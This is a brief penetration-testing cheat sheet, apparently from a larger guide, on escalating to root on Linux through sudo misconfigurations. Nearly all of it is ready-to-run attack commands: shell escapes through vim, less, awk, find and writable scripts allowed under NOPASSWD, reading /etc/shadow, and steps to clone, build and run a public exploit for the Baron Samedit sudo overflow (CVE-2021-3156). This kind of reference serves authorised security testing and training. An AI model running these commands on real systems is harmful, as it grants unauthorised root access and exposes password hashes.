# Sudo Misconfigurations

Sudo rules are the most common privilege escalation vector in real engagements. Check `sudo -l` immediately upon gaining a shell.

```bash
# List sudo permissions for current user
sudo -l
sudo --version
cat /etc/sudoers 2>/dev/null
```

### NOPASSWD Exploitation

```bash
# If sudo allows vi/vim NOPASSWD
sudo vim -c '!bash'

# If sudo allows less NOPASSWD
sudo less /etc/shadow
!/bin/bash

# If sudo allows awk NOPASSWD
sudo awk 'BEGIN {system("/bin/bash")}'

# If sudo allows find NOPASSWD
sudo find /tmp -exec /bin/bash \;

# If sudo allows env NOPASSWD (LD_PRELOAD)
# See LD_PRELOAD section below

# If sudo allows a script you can write to
echo '/bin/bash' > /path/to/writable_script.sh
sudo /path/to/writable_script.sh

# If sudo allows running as another user
sudo -u targetuser /bin/bash
```

### Baron Samedit -- CVE-2021-3156

```bash
# Check if vulnerable (sudo 1.8.2 through 1.8.31p2, 1.9.0 through 1.9.5p1)
sudoedit -s '\' $(python3 -c 'print("A"*1000)')
# If it crashes/segfaults, it is likely vulnerable

# Exploit (multiple public PoCs available)
git clone https://github.com/blasty/CVE-2021-3156.git
cd CVE-2021-3156
make
./sudo-hax-me-a-sandwich <target_number>

# Check target OS for correct offset
cat /etc/os-release
```

This heap-based buffer overflow in sudoedit affects a wide range of Linux distributions. It provides direct root access without needing any sudo permissions.

---
